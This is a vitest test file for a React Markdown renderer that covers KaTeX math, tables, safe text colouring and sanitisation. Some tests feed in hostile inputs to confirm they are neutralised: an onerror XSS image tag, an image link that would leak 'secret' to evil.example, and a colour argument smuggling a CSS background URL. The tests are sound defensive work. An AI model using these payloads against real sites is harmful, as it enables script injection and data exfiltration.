import { render } from '@testing-library/react';
import { describe, expect, it } from 'vitest';
import { MarkdownRenderer } from './MarkdownRenderer';

function renderMarkdown(source: string): HTMLElement {
  return render(<MarkdownRenderer>{source}</MarkdownRenderer>).container;
}

describe('MarkdownRenderer', () => {
  it('renders $$...$$ on its own line as display math', () => {
    const container = renderMarkdown('Thus\n$$x = 1$$\n\n- $$y = 2$$\n- and $$z$$ inline');
    expect(container.querySelectorAll('.katex-display')).toHaveLength(2);
    expect(container.querySelectorAll('.katex')).toHaveLength(3);
  });

  it('renders multi-line display math without a code block around it', () => {
    const container = renderMarkdown('$$\n\\begin{pmatrix} 1 & 2 \\end{pmatrix}\n$$');
    expect(container.querySelector('.katex-display')).toBeInTheDocument();
    expect(container.querySelector('pre')).not.toBeInTheDocument();
  });

  it('renders math inside tables', () => {
    const container = renderMarkdown('| n | f |\n|---|---|\n| 1 | $\\frac{1}{2}$ |');
    expect(container.querySelector('td .katex')).toBeInTheDocument();
  });

  it('shows raw HTML as text', () => {
    const container = renderMarkdown('<img src=x onerror=alert(1)> <b>bold</b>');
    expect(container.querySelector('img, b')).not.toBeInTheDocument();
    expect(container).toHaveTextContent('<b>bold</b>');
  });

  it('never loads images, which could leak canvas content through their URL', () => {
    const container = renderMarkdown('![a diagram](https://evil.example/?q=secret)');
    expect(container.querySelector('img')).not.toBeInTheDocument();
    expect(container).toHaveTextContent('a diagram');
  });

  it('shows broken LaTeX instead of failing', () => {
    expect(renderMarkdown('$\\frac{1$ and more')).toHaveTextContent('and more');
  });

  it('renders safe \\textcolor and \\textcolor[HTML] spans with validated colors', () => {
    const container = renderMarkdown(
      '\\textcolor{red}{hello} \\textcolor[HTML]{E6194B}{world} \\textcolor{red}{**bold**}',
    );
    const spans = container.querySelectorAll('span[data-ink-color]');
    expect(spans).toHaveLength(3);
    expect(spans[0]).toHaveAttribute('data-ink-color', 'ink.red');
    expect((spans[0] as HTMLElement).style.color).toBe('var(--ink-red, var(--ink-default))');
    expect(spans[0]).toHaveTextContent('hello');
    expect(spans[1]).toHaveAttribute('data-ink-color', '#e6194b');
    expect(spans[1]).toHaveStyle({ color: '#e6194b' });
    expect(spans[1]).toHaveTextContent('world');
    expect(spans[2]?.querySelector('strong')).toHaveTextContent('bold');
  });

  it('unwraps unsafe or invalid colors without emitting style attributes', () => {
    const container = renderMarkdown('\\textcolor{red;background:url(x)}{safe}');
    expect(container.querySelector('[data-ink-color], [style]')).not.toBeInTheDocument();
    expect(container).toHaveTextContent('safe');
  });

  it('keeps raw HTML spans as literal text and leaves inline code untouched', () => {
    const container = renderMarkdown('<span style="color:red">hi</span> `\\textcolor{red}{code}`');
    expect(container.querySelector('span[data-ink-color], span[style]')).not.toBeInTheDocument();
    expect(container).toHaveTextContent('<span style="color:red">hi</span>');
    expect(container.querySelector('code')).toHaveTextContent('\\textcolor{red}{code}');
  });
});
